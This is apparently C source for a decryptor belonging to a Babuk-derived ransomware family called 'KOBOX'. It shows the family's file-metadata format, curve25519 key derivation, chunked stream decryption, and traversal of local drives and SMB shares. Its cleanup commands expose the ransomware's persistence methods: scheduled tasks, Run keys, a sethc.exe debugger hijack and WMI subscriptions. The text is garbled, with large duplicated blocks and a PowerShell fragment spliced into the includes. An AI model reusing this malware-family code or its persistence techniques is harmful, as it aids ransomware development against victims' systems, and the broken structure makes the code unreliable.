        MoveFileExW(filePath, newName, MOVEFILE_WRITE_THROUGH | MOVEFILE_REPLACE_EXISTING);

        fileOffset.QuadPart = 0;
        HANDLE hFile = CreateFileW(newName, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
        /* newName stays allocated for the rename-back path */

        DWORD dwRead;
        DWORD dwWrite;

        BABUK_KEYS babuk_keys;
        BABUK_FILEMETA babuk_meta;

        ECRYPT_ctx ctx;

        if (hFile != INVALID_HANDLE_VALUE) {
        rescan:;
            BYTE dhsc[32];
            GetFileSizeEx(hFile, &fileSize);
            if (fileSize.QuadPart >= (LONGLONG)sizeof(BABUK_FILEMETA)) {
                if (BYTE* ioBuffer = (BYTE*)_halloc(CONST_CHUNK)) {
                    fileOffset.QuadPart = fileSize.QuadPart - sizeof(BABUK_FILEMETA);
                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                    ReadFile(hFile, (BYTE*)&babuk_meta, sizeof(BABUK_FILEMETA), &dwRead, 0);

                    if (
                        babuk_meta.flag1 == 0x4d4f4e4559414b53 && babuk_meta.flag2 == 0x2121323032365f31 &&
                        babuk_meta.flag3 == 0x5f5245564f434552 && babuk_meta.flag4 == 0x2121584f424f4b
                        ) {
                        fileSize.QuadPart -= sizeof(BABUK_FILEMETA);

                        curve25519_donna(dhsc, (u8*)m_priv, babuk_meta.curve25519_pub);
                        SHA512_Simple(dhsc, 32, (BYTE*)&babuk_keys);
                        BYTE hk[64]; SHA512_Simple(dhsc, 32, hk);
                        BYTE chk[32]; _meta_hmac(hk, (BYTE*)&babuk_meta, offsetof(BABUK_FILEMETA, hmac), chk);
                        BOOL keyok = babuk_meta.xcrc32_hash == xcrc32((BYTE*)&babuk_keys, sizeof(BABUK_KEYS));
                        if (keyok && _tag_eq(chk, babuk_meta.hmac, 32)) {
                            SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                            SetEndOfFile(hFile);

                            ECRYPT_keysetup(&ctx, babuk_keys.enc_key, 256, 256);
                            ECRYPT_ivsetup(&ctx, babuk_keys.enc_vec);

                            fileOffset.QuadPart = 0;
                            SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                            if (fileSize.QuadPart <= (LONGLONG)CONST_CHUNK * CONST_BLOCKS) {
                                LONGLONG left = fileSize.QuadPart;
                                while (left > 0) {
                                    DWORD want = (DWORD)(left > CONST_CHUNK ? CONST_CHUNK : left);
                                    if (!ReadFile(hFile, ioBuffer, want, &dwRead, 0) || dwRead != want) break;
                                    ECRYPT_process_bytes(0, &ctx, ioBuffer, ioBuffer, dwRead);
                                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                                    if (!WriteFile(hFile, ioBuffer, dwRead, &dwWrite, 0) || dwWrite != dwRead) break;
                                    fileOffset.QuadPart += dwRead;
                                    left -= dwRead;
                                }
                            }
                            else {
                                LONGLONG blockOff[CONST_BLOCKS];
                                blockOff[0] = 0;
                                blockOff[1] = babuk_meta.off_mid < (LONGLONG)CONST_CHUNK || babuk_meta.off_mid > fileSize.QuadPart - 2 * (LONGLONG)CONST_CHUNK ? (fileSize.QuadPart / 2) - (CONST_CHUNK / 2) : babuk_meta.off_mid;
                                blockOff[2] = fileSize.QuadPart - CONST_CHUNK;
                                for (int b = 0; b < CONST_BLOCKS; b++) {
                                    fileOffset.QuadPart = blockOff[b];
                                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                                    if (!ReadFile(hFile, ioBuffer, CONST_CHUNK, &dwRead, 0) || dwRead != CONST_CHUNK) break;
                                    ECRYPT_process_bytes(0, &ctx, ioBuffer, ioBuffer, dwRead);
                                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                                    if (!WriteFile(hFile, ioBuffer, dwRead, &dwWrite, 0) || dwWrite != dwRead) break;
                                }
                            }

                            goto rescan;
                        }
                        else {
                            MessageBoxW(0, filePath, keyok ? L"KOBOX - integrity error" : L"KOBOX - key error", MB_ICONERROR | MB_TOPMOST);
                        }
                    }
                    else { MoveFileExW(newName, filePath, MOVEFILE_WRITE_THROUGH | MOVEFILE_REPLACE_EXISTING); } _hfree(ioBuffer);
                }
            }
            CloseHandle(hFile);
        }
    }
}

DWORD WINAPI lilBabuk(LPVOID lpData) {
    while (WCHAR* file = _que_pop()) {
        _decrypt_file(file);
        _hfree(file);
    }
    ExitThread(0);
}

void find_files_recursive(LPCWSTR dirPath)
{
    DWORD dwO;
    if (WCHAR* localDir = (WCHAR*)_halloc(32768 * sizeof(WCHAR)))
    {
        WIN32_FIND_DATAW fd;
        lstrcpyW(localDir, dirPath);
        lstrcatW(localDir, L"\\*");
        HANDLE hIter = FindFirstFileW(localDir, &fd);
        if (hIter != INVALID_HANDLE_VALUE)
        {
            do
            {
                if (_prefix_ci(fd.cFileName, L"usrclass.dat", 12)) goto skip;
                if (_prefix_ci(fd.cFileName, L"ntuser.dat", 10)) goto skip;
                for (DWORD i = 0; i < _countof(black); ++i) {
                    if (black[i] && !lstrcmpiW(fd.cFileName, black[i])) {
                        goto skip;
                    }
                }

                lstrcpyW(localDir, dirPath);
                lstrcatW(localDir, L"\\");
                lstrcatW(localDir, fd.cFileName);

                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                {
                    find_files_recursive(localDir);
                }
                else {
                    for (int i = lstrlenW(fd.cFileName) - 1; i >= 0; i--) {
                        if (fd.cFileName[i] == L'.') {
                            if (lstrcmpiW(fd.cFileName + i, g_ext) == 0) {
                                _que_push(localDir);
                            }
                            else goto skip;
                        }
                    }
                }
            skip:;
            } while (FindNextFileW(hIter, &fd));
            FindClose(hIter);
            lstrcpyW(localDir, dirPath);
            lstrcatW(localDir, L"\\" NOTE_FILE_NAME);

            DeleteFileW(localDir);
        }
        _hfree(localDir);
    }
}

void find_files_network(LPNETRESOURCEW netRes)
{
    HANDLE hEnum;
    DWORD dwEntries = -1;
    DWORD cbBuffer = 1024 * 16;
    if (pWNetOpenEnumW(RESOURCE_GLOBALNET, RESOURCETYPE_ANY, RESOURCEUSAGE_ALL, netRes, &hEnum) == NO_ERROR)
    {
        if (netRes = (LPNETRESOURCEW)_halloc(cbBuffer))
        {
            while (pWNetEnumResourceW(hEnum, &dwEntries, netRes, &cbBuffer) == NO_ERROR)
            {
                for (DWORD i = 0; i < dwEntries; ++i)
                {
                    if ((netRes[i].dwUsage & RESOURCEUSAGE_CONTAINER) == RESOURCEUSAGE_CONTAINER) 
                        find_files_network(&netRes[i]);
                    else {
                        find_files_recursive(netRes[i].lpRemoteName);
                    }
                }
            }
            _hfree(netRes);
        }
        pWNetCloseEnum(hEnum);
    }
}

void enum_shares(LPCWSTR addr) {
    PSHARE_INFO_1 BufPtr, p;
    NET_API_STATUS res;
    DWORD er = 0, tr = 0, resume = 0, i;
    WCHAR unc[300];

    do
    {
        res = pNetShareEnum((LPWSTR)addr, 1, (LPBYTE*)&BufPtr, MAX_PREFERRED_LENGTH, &er, &tr, &resume);
        if (res == ERROR_SUCCESS || res == ERROR_MORE_DATA)
        {
            p = BufPtr;
            for (i = 1; i <= er; i++)
            {
                if (p->shi1_type == STYPE_DISKTREE || p->shi1_type == STYPE_SPECIAL) {
                    if (lstrlenW(p->shi1_netname) > 2 && lstrcmpW(p->shi1_netname, L"ADMIN$") != 0) {
                        lstrcpyW(unc, L"\\\\");
                        lstrcatW(unc, addr);
                        lstrcatW(unc, L"\\");
                        lstrcatW(unc, p->shi1_netname);
                        find_files_recursive(unc);
                    }
                }
                p++;
            }
            pNetApiBufferFree(BufPtr);
        }
    } while (res == ERROR_MORE_DATA);
}

static void _unpersist();

void entry() {
    _mpriv_init();
    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

    HANDLE hMutex = OpenMutexA(MUTEX_ALL_ACCESS, 0, VERSION_MUTEX);
    if (!hMutex) hMutex = CreateMutexA(0, 0, VERSION_MUTEX);
    else ExitProcess(0);

    SetProcessShutdownParameters(0, 0);
    if (!argz_option(argc, argv, L"nopersist")) _unpersist();

    _mem_initialize();
    ECRYPT_init();

    if (WCHAR* testfile = argz_value(argc, argv, L"testfile")) {
        _decrypt_file(testfile);
        ExitProcess(0);
    }

    SHEmptyRecycleBinA(0, 0, SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND);

    SYSTEM_INFO lcSysInfo;
    GetSystemInfo(&lcSysInfo);
    DWORD dwThreads = lcSysInfo.dwNumberOfProcessors * 2;
    _que_initialize(lcSysInfo.dwNumberOfProcessors * 3);

    WCHAR* lanPos = argz_value(argc, argv, L"lan"); WCHAR* argPaths = argz_value(argc, argv, L"paths"); WCHAR* argShares = argz_value(argc, argv, L"shares"); bool confined = (argPaths != 0 || argShares != 0);
    LPNETRESOURCEW lpRes = 0;
    if (HANDLE* hThreads = (HANDLE*)_halloc(dwThreads * sizeof(HANDLE))) {
        for (int i = 0; i < dwThreads; i++) {
            hThreads[i] = CreateThread(0, 0, lilBabuk, 0, 0, 0);
        }

        if (WCHAR* shares = argz_value(argc, argv, L"shares")) {
            int count = 1;
            int len = lstrlenW(shares);
            for (int i = 0; i < len; i++) {
                if (shares[i] == L',') {
                    shares[i] = L'\0';
                    count++;
                }
            }
            do {
                WCHAR* share = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(shares) + 1));
                lstrcpyW(share, shares);
                enum_shares(share);
                _hfree(share);

                shares += lstrlenW(shares) + 1;
            } while (--count);
        }

        if (WCHAR* paths = argz_value(argc, argv, L"paths")) {
            int count = 1;
            int len = lstrlenW(paths);
            for (int i = 0; i < len; i++) {
                if (paths[i] == L',') {
                    paths[i] = L'\0';
                    count++;
                }
            }
            do {
                WCHAR* path = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(paths) + 1));
                lstrcpyW(path, paths);
                find_files_recursive(path);
                _hfree(path);

                paths += lstrlenW(paths) + 1;
            } while (--count);
        }

        if (!confined && lstrcmpW(lanPos, L"before") == 0) {
            find_files_network(lpRes);
        }

        if (DWORD dwDrives = confined ? 0 : GetLogicalDrives()) {
            for (WCHAR disk = L'A'; disk <= L'Z'; ++disk)
            {
                if (dwDrives & 1)
                {
                    if (WCHAR* driveBuffer = (WCHAR*)_halloc(7 * sizeof(WCHAR))) {
                        lstrcpyW(driveBuffer, L"\\\\?\\");
                        lstrcpyW(driveBuffer + 5, L":");
                        driveBuffer[4] = disk;

                        if (DWORD driveType = GetDriveTypeW(driveBuffer)) {
                            if (driveType != DRIVE_CDROM) {
                                if (driveType != DRIVE_REMOTE) {
                                    find_files_recursive(driveBuffer);
                                }
                                else {
                                    DWORD remoteDrvSize = 260;
                                    if (WCHAR* remoteDrv = (WCHAR*)_halloc(remoteDrvSize * sizeof(WCHAR)))
                                    {
                                        if (pWNetGetConnectionW(&driveBuffer[4], remoteDrv, &remoteDrvSize) == NO_ERROR) {
                                            find_files_recursive(remoteDrv);
                                            _hfree(remoteDrv);
                                        }
                                    }
                                }
                            }
                        }
                        _hfree(driveBuffer);
                    }
                }
                dwDrives >>= 1;
            }
        }

        if (!confined && (lstrcmpW(lanPos, L"after") == 0 || lanPos == 0)) {
            find_files_network(lpRes);
        }

        for (int i = 0; i < dwThreads; i++) {
            _que_push(0);
        }
        WaitForMultipleObjects(dwThreads, hThreads, TRUE, INFINITE);
        for (int i = 0; i < dwThreads; i++) {
            CloseHandle(hThreads[i]);
        }

        _hfree(hThreads);
    }

    ExitProcess(0);
}

#include <wbemcli.h>
#pragma comment(lib, "ole32")
#pragma comment(lib, "oleaut32")

static void _wmi_unpersist() {
    HRESULT ci = CoInitializeEx(0, COINIT_MULTITHREADED);
    if (FAILED(ci) && ci != RPC_E_CHANGED_MODE) return;
    IWbemLocator* loc = 0; IWbemServices* s = 0;
    do {
        if (FAILED(CoCreateInstance(__uuidof(WbemLocator), 0, CLSCTX_INPROC_SERVER, __uuidof(IWbemLocator), (void**)&loc))) break;
        BSTR ns = SysAllocString(L"ROOT\\SUBSCRIPTION");
        HRESULT hr = loc->ConnectServer(ns, 0, 0, 0, 0, 0, 0, &s);
        SysFreeString(ns);
        if (FAILED(hr)) break;
        CoSetProxyBlanket(s, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, 0, RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, 0, EOAC_NONE);
        WCHAR tid[96], pp[4][176];
        lstrcpyW(tid, ID_SVC); lstrcatW(tid, L"_t");
        lstrcpyW(pp[0], L"__FilterToConsumerBinding.Filter=\"__EventFilter.Name=\\\""); lstrcatW(pp[0], tid); lstrcatW(pp[0], L"\\\"\",Consumer=\"CommandLineEventConsumer.Name=\\\""); lstrcatW(pp[0], tid); lstrcatW(pp[0], L"\\\"\"");
        lstrcpyW(pp[1], L"CommandLineEventConsumer.Name=\""); lstrcatW(pp[1], tid); lstrcatW(pp[1], L"\"");
        lstrcpyW(pp[2], L"__EventFilter.Name=\""); lstrcatW(pp[2], tid); lstrcatW(pp[2], L"\"");
        lstrcpyW(pp[3], L"__IntervalTimerInstruction.TimerId=\""); lstrcatW(pp[3], tid); lstrcatW(pp[3], L"\"");
        for (int i = 0; i < 4; i++) { BSTR b = SysAllocString(pp[i]); if (b) { s->DeleteInstance(b, 0, 0, 0); SysFreeString(b); } }
    } while (0);
    if (s) s->Release();
    if (loc) loc->Release();
    if (SUCCEEDED(ci)) CoUninitialize();
}

static void _cat(WCHAR* o, const WCHAR* a) { lstrcatW(o, a); }
static void _build_disarm(WCHAR* cl) {
    cl[0] = 0;
    _cat(cl, L"cmd.exe /c schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1 & schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_GUARD); _cat(cl, L"\" >nul 2>&1 & schtasks /Delete /F /TN \"\\Microsoft\\Windows\\"); _cat(cl, ID_GUARD); _cat(cl, L"2\" >nul 2>&1 & reg delete \"HKCU\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v "); _cat(cl, ID_SVC); _cat(cl, L" /f >nul 2>&1 & reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\" /v "); _cat(cl, ID_SVC); _cat(cl, L" /f >nul 2>&1 & reg delete \"HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\sethc.exe\" /f >nul 2>&1 & del /f /q \"%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"); _cat(cl, ID_DROP); _cat(cl, L"\" >nul 2>&1 & del /f /q \"%ProgramData%\\"); _cat(cl, ID_SVC); _cat(cl, L"\\.done\" >nul 2>&1 & rmdir /s /q \"%LOCALAPPDATA%\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1 & rmdir /s /q \"%ProgramData%\\"); _cat(cl, ID_SVC); _cat(cl, L"\" >nul 2>&1");
}

static void _unpersist() {
    WCHAR cl[2048];
    _build_disarm(cl);
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    if (CreateProcessW(0, cl, 0, 0, 0, CREATE_NO_WINDOW, 0, 0, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 20000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    _wmi_unpersist();
}
.Name -eq '"); lstrcatW(c, t); lstrcatW(c, L"'} | Remove-CimInstance -EA 0; Get-CimInstance -Namespace root/subscription -ClassName __IntervalTimerInstruction | Where-Object {#include <Windows.h>
#include <TlHelp32.h>
#include <RestartManager.h>
#include <Wbemprov.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <lm.h>

#include "hash/crc32.h"
#include "hash/sha512.h"
#include "eSTREAM/ecrypt-sync.h"
#include "ecc/curve25519-donna.h"

#include "memory.h"
#include "queue.h"
#include "args.h"
#include "identity.h"
#include "strblob.h"
#include "api.h"
#include "sysc.h"

#pragma comment(lib, "iphlpapi.lib")
#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "wbemuuid.lib")
#pragma comment(lib, "rstrtmgr.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "mpr.lib")

#pragma comment(linker, "/ENTRY:entry")
/* no section merge - changes layout and hash */

#define NOTE_FILE_NAME L"SECURITY_NOTICE.txt"
static BOOL _prefix_ci(LPCWSTR a, LPCWSTR b, int n) {
    for (int i = 0; i < n; i++) {
        WCHAR x = a[i], y = b[i];
        if (x >= L'A' && x <= L'Z') x += 32;
        if (y >= L'A' && y <= L'Z') y += 32;
        if (x != y) return FALSE;
        if (!x) return TRUE;
    }
    return TRUE;
}

static const WCHAR* black[] = { L"Windows", L"Windows.old", L"Tor Browser", L"Internet Explorer", L"Google", L"Opera", L"Opera Software", L"Mozilla", L"Mozilla Firefox", L"$Recycle.Bin", L"ProgramData", L"All Users", L"autorun.inf", L"boot.ini", L"bootfont.bin", L"bootsect.bak", L"bootmgr", L"bootmgr.efi", L"bootmgfw.efi", L"BOOTNXT", L"bootsect.bak", L"desktop.ini", L"iconcache.db", L"ntldr", L"ntuser.dat", L"ntuser.dat.log", L"ntuser.ini", L"thumbs.db", L"ecdh_pub_k.bin", L"Program Files", L"Program Files (x86)", L"..", L"." };

static BYTE m_priv_x[32] = "curvpatternxxxxxxxxxxxxxxxxxxxx";
static BYTE m_mask[32] = "kobxmaskxxxxxxxxxxxxxxxxxxxxxxx";
static BYTE m_priv[32];
static void _mpriv_init(void) { for (int i = 0; i < 32; i++) m_priv[i] = (BYTE)(m_priv_x[i] ^ m_mask[i]); }

#define VERSION_MUTEX ID_MUTEX

#define RANSOM_EXT L".kobox"
#define RANSOM_EXT_LEN (sizeof(RANSOM_EXT)/sizeof(WCHAR) - 1)
static WCHAR g_ext[24] = L"extpatt.koboxxxxxxxx";

#define CONST_BLOCK_PLUS 0x100000
#define CONST_BLOCK_MINUS -CONST_BLOCK_PLUS

#define CONST_LARGE_FILE 0x1400000
#define CONST_MEDIUM_FILE 0x500000
#define CONST_CHUNK 0x400000
#define CONST_BLOCKS 3

struct BABUK_KEYS {
    BYTE                 enc_key[32];
    BYTE                 enc_vec[32];
};

struct BABUK_FILEMETA {
    BYTE          curve25519_pub[32];
    DWORD                xcrc32_hash;
    LONGLONG                   flag1;
    LONGLONG                   flag2;
    LONGLONG                   flag3;
    LONGLONG                   flag4;
    LONGLONG                 off_head;
    LONGLONG                  off_mid;
    DWORD                      clen;
    BYTE                     hmac[32];
};

static void _meta_hmac(const BYTE* key64, const BYTE* msg, DWORD len, BYTE* out32) {
    BYTE ip[128], op[128], ib[512], ob[192], d[64];
    for (int i = 0; i < 128; i++) { BYTE k = i < 64 ? key64[i] : 0; ip[i] = (BYTE)(k ^ 0x36); op[i] = (BYTE)(k ^ 0x5c); }
    _memcpy(ib, ip, 128); _memcpy(ib + 128, msg, len);
    SHA512_Simple(ib, 128 + len, d);
    _memcpy(ob, op, 128); _memcpy(ob + 128, d, 64);
    SHA512_Simple(ob, 192, d);
    _memcpy(out32, d, 32);
}
static BOOL _tag_eq(const BYTE* a, const BYTE* b, DWORD n) {
    BYTE d = 0;
    for (DWORD i = 0; i < n; i++) d |= (BYTE)(a[i] ^ b[i]);
    return d == 0;
}


void _decrypt_file(WCHAR* filePath) {
    LARGE_INTEGER fileSize;
    LARGE_INTEGER fileOffset;



    if (WCHAR* newName = (WCHAR*)_halloc(32768 * sizeof(WCHAR))) {
        lstrcpyW(newName, filePath);
        (newName + (lstrlenW(filePath) - lstrlenW(g_ext)))[0] = L'\0';
        MoveFileExW(filePath, newName, MOVEFILE_WRITE_THROUGH | MOVEFILE_REPLACE_EXISTING);

        fileOffset.QuadPart = 0;
        HANDLE hFile = CreateFileW(newName, GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ, 0, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, 0);
        /* newName stays allocated for the rename-back path */

        DWORD dwRead;
        DWORD dwWrite;

        BABUK_KEYS babuk_keys;
        BABUK_FILEMETA babuk_meta;

        ECRYPT_ctx ctx;

        if (hFile != INVALID_HANDLE_VALUE) {
        rescan:;
            BYTE dhsc[32];
            GetFileSizeEx(hFile, &fileSize);
            if (fileSize.QuadPart >= (LONGLONG)sizeof(BABUK_FILEMETA)) {
                if (BYTE* ioBuffer = (BYTE*)_halloc(CONST_CHUNK)) {
                    fileOffset.QuadPart = fileSize.QuadPart - sizeof(BABUK_FILEMETA);
                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                    ReadFile(hFile, (BYTE*)&babuk_meta, sizeof(BABUK_FILEMETA), &dwRead, 0);

                    if (
                        babuk_meta.flag1 == 0x4d4f4e4559414b53 && babuk_meta.flag2 == 0x2121323032365f31 &&
                        babuk_meta.flag3 == 0x5f5245564f434552 && babuk_meta.flag4 == 0x2121584f424f4b
                        ) {
                        fileSize.QuadPart -= sizeof(BABUK_FILEMETA);

                        curve25519_donna(dhsc, (u8*)m_priv, babuk_meta.curve25519_pub);
                        SHA512_Simple(dhsc, 32, (BYTE*)&babuk_keys);
                        BYTE hk[64]; SHA512_Simple(dhsc, 32, hk);
                        BYTE chk[32]; _meta_hmac(hk, (BYTE*)&babuk_meta, offsetof(BABUK_FILEMETA, hmac), chk);
                        BOOL keyok = babuk_meta.xcrc32_hash == xcrc32((BYTE*)&babuk_keys, sizeof(BABUK_KEYS));
                        if (keyok && _tag_eq(chk, babuk_meta.hmac, 32)) {
                            SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                            SetEndOfFile(hFile);

                            ECRYPT_keysetup(&ctx, babuk_keys.enc_key, 256, 256);
                            ECRYPT_ivsetup(&ctx, babuk_keys.enc_vec);

                            fileOffset.QuadPart = 0;
                            SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                            if (fileSize.QuadPart <= (LONGLONG)CONST_CHUNK * CONST_BLOCKS) {
                                LONGLONG left = fileSize.QuadPart;
                                while (left > 0) {
                                    DWORD want = (DWORD)(left > CONST_CHUNK ? CONST_CHUNK : left);
                                    if (!ReadFile(hFile, ioBuffer, want, &dwRead, 0) || dwRead != want) break;
                                    ECRYPT_process_bytes(0, &ctx, ioBuffer, ioBuffer, dwRead);
                                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                                    if (!WriteFile(hFile, ioBuffer, dwRead, &dwWrite, 0) || dwWrite != dwRead) break;
                                    fileOffset.QuadPart += dwRead;
                                    left -= dwRead;
                                }
                            }
                            else {
                                LONGLONG blockOff[CONST_BLOCKS];
                                blockOff[0] = 0;
                                blockOff[1] = babuk_meta.off_mid < (LONGLONG)CONST_CHUNK || babuk_meta.off_mid > fileSize.QuadPart - 2 * (LONGLONG)CONST_CHUNK ? (fileSize.QuadPart / 2) - (CONST_CHUNK / 2) : babuk_meta.off_mid;
                                blockOff[2] = fileSize.QuadPart - CONST_CHUNK;
                                for (int b = 0; b < CONST_BLOCKS; b++) {
                                    fileOffset.QuadPart = blockOff[b];
                                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                                    if (!ReadFile(hFile, ioBuffer, CONST_CHUNK, &dwRead, 0) || dwRead != CONST_CHUNK) break;
                                    ECRYPT_process_bytes(0, &ctx, ioBuffer, ioBuffer, dwRead);
                                    SetFilePointerEx(hFile, fileOffset, 0, FILE_BEGIN);
                                    if (!WriteFile(hFile, ioBuffer, dwRead, &dwWrite, 0) || dwWrite != dwRead) break;
                                }
                            }

                            goto rescan;
                        }
                        else {
                            MessageBoxW(0, filePath, keyok ? L"KOBOX - integrity error" : L"KOBOX - key error", MB_ICONERROR | MB_TOPMOST);
                        }
                    }
                    else { MoveFileExW(newName, filePath, MOVEFILE_WRITE_THROUGH | MOVEFILE_REPLACE_EXISTING); } _hfree(ioBuffer);
                }
            }
            CloseHandle(hFile);
        }
    }
}

DWORD WINAPI lilBabuk(LPVOID lpData) {
    while (WCHAR* file = _que_pop()) {
        _decrypt_file(file);
        _hfree(file);
    }
    ExitThread(0);
}

void find_files_recursive(LPCWSTR dirPath)
{
    DWORD dwO;
    if (WCHAR* localDir = (WCHAR*)_halloc(32768 * sizeof(WCHAR)))
    {
        WIN32_FIND_DATAW fd;
        lstrcpyW(localDir, dirPath);
        lstrcatW(localDir, L"\\*");
        HANDLE hIter = FindFirstFileW(localDir, &fd);
        if (hIter != INVALID_HANDLE_VALUE)
        {
            do
            {
                if (_prefix_ci(fd.cFileName, L"usrclass.dat", 12)) goto skip;
                if (_prefix_ci(fd.cFileName, L"ntuser.dat", 10)) goto skip;
                for (DWORD i = 0; i < _countof(black); ++i) {
                    if (black[i] && !lstrcmpiW(fd.cFileName, black[i])) {
                        goto skip;
                    }
                }

                lstrcpyW(localDir, dirPath);
                lstrcatW(localDir, L"\\");
                lstrcatW(localDir, fd.cFileName);

                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)
                {
                    find_files_recursive(localDir);
                }
                else {
                    for (int i = lstrlenW(fd.cFileName) - 1; i >= 0; i--) {
                        if (fd.cFileName[i] == L'.') {
                            if (lstrcmpiW(fd.cFileName + i, g_ext) == 0) {
                                _que_push(localDir);
                            }
                            else goto skip;
                        }
                    }
                }
            skip:;
            } while (FindNextFileW(hIter, &fd));
            FindClose(hIter);
            lstrcpyW(localDir, dirPath);
            lstrcatW(localDir, L"\\" NOTE_FILE_NAME);

            DeleteFileW(localDir);
        }
        _hfree(localDir);
    }
}

void find_files_network(LPNETRESOURCEW netRes)
{
    HANDLE hEnum;
    DWORD dwEntries = -1;
    DWORD cbBuffer = 1024 * 16;
    if (pWNetOpenEnumW(RESOURCE_GLOBALNET, RESOURCETYPE_ANY, RESOURCEUSAGE_ALL, netRes, &hEnum) == NO_ERROR)
    {
        if (netRes = (LPNETRESOURCEW)_halloc(cbBuffer))
        {
            while (pWNetEnumResourceW(hEnum, &dwEntries, netRes, &cbBuffer) == NO_ERROR)
            {
                for (DWORD i = 0; i < dwEntries; ++i)
                {
                    if ((netRes[i].dwUsage & RESOURCEUSAGE_CONTAINER) == RESOURCEUSAGE_CONTAINER) 
                        find_files_network(&netRes[i]);
                    else {
                        find_files_recursive(netRes[i].lpRemoteName);
                    }
                }
            }
            _hfree(netRes);
        }
        pWNetCloseEnum(hEnum);
    }
}

void enum_shares(LPCWSTR addr) {
    PSHARE_INFO_1 BufPtr, p;
    NET_API_STATUS res;
    DWORD er = 0, tr = 0, resume = 0, i;
    WCHAR unc[300];

    do
    {
        res = pNetShareEnum((LPWSTR)addr, 1, (LPBYTE*)&BufPtr, MAX_PREFERRED_LENGTH, &er, &tr, &resume);
        if (res == ERROR_SUCCESS || res == ERROR_MORE_DATA)
        {
            p = BufPtr;
            for (i = 1; i <= er; i++)
            {
                if (p->shi1_type == STYPE_DISKTREE || p->shi1_type == STYPE_SPECIAL) {
                    if (lstrlenW(p->shi1_netname) > 2 && lstrcmpW(p->shi1_netname, L"ADMIN$") != 0) {
                        lstrcpyW(unc, L"\\\\");
                        lstrcatW(unc, addr);
                        lstrcatW(unc, L"\\");
                        lstrcatW(unc, p->shi1_netname);
                        find_files_recursive(unc);
                    }
                }
                p++;
            }
            pNetApiBufferFree(BufPtr);
        }
    } while (res == ERROR_MORE_DATA);
}

static void _unpersist();

void entry() {
    _mpriv_init();
    int argc = 0;
    LPWSTR* argv = CommandLineToArgvW(GetCommandLineW(), &argc);

    HANDLE hMutex = OpenMutexA(MUTEX_ALL_ACCESS, 0, VERSION_MUTEX);
    if (!hMutex) hMutex = CreateMutexA(0, 0, VERSION_MUTEX);
    else ExitProcess(0);

    SetProcessShutdownParameters(0, 0);
    if (!argz_option(argc, argv, L"nopersist")) _unpersist();

    _mem_initialize();
    ECRYPT_init();

    if (WCHAR* testfile = argz_value(argc, argv, L"testfile")) {
        _decrypt_file(testfile);
        ExitProcess(0);
    }

    SHEmptyRecycleBinA(0, 0, SHERB_NOCONFIRMATION | SHERB_NOPROGRESSUI | SHERB_NOSOUND);

    SYSTEM_INFO lcSysInfo;
    GetSystemInfo(&lcSysInfo);
    DWORD dwThreads = lcSysInfo.dwNumberOfProcessors * 2;
    _que_initialize(lcSysInfo.dwNumberOfProcessors * 3);

    WCHAR* lanPos = argz_value(argc, argv, L"lan"); WCHAR* argPaths = argz_value(argc, argv, L"paths"); WCHAR* argShares = argz_value(argc, argv, L"shares"); bool confined = (argPaths != 0 || argShares != 0);
    LPNETRESOURCEW lpRes = 0;
    if (HANDLE* hThreads = (HANDLE*)_halloc(dwThreads * sizeof(HANDLE))) {
        for (int i = 0; i < dwThreads; i++) {
            hThreads[i] = CreateThread(0, 0, lilBabuk, 0, 0, 0);
        }

        if (WCHAR* shares = argz_value(argc, argv, L"shares")) {
            int count = 1;
            int len = lstrlenW(shares);
            for (int i = 0; i < len; i++) {
                if (shares[i] == L',') {
                    shares[i] = L'\0';
                    count++;
                }
            }
            do {
                WCHAR* share = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(shares) + 1));
                lstrcpyW(share, shares);
                enum_shares(share);
                _hfree(share);

                shares += lstrlenW(shares) + 1;
            } while (--count);
        }

        if (WCHAR* paths = argz_value(argc, argv, L"paths")) {
            int count = 1;
            int len = lstrlenW(paths);
            for (int i = 0; i < len; i++) {
                if (paths[i] == L',') {
                    paths[i] = L'\0';
                    count++;
                }
            }
            do {
                WCHAR* path = (WCHAR*)_halloc(sizeof(WCHAR) * (lstrlenW(paths) + 1));
                lstrcpyW(path, paths);
                find_files_recursive(path);
                _hfree(path);

                paths += lstrlenW(paths) + 1;
            } while (--count);
        }
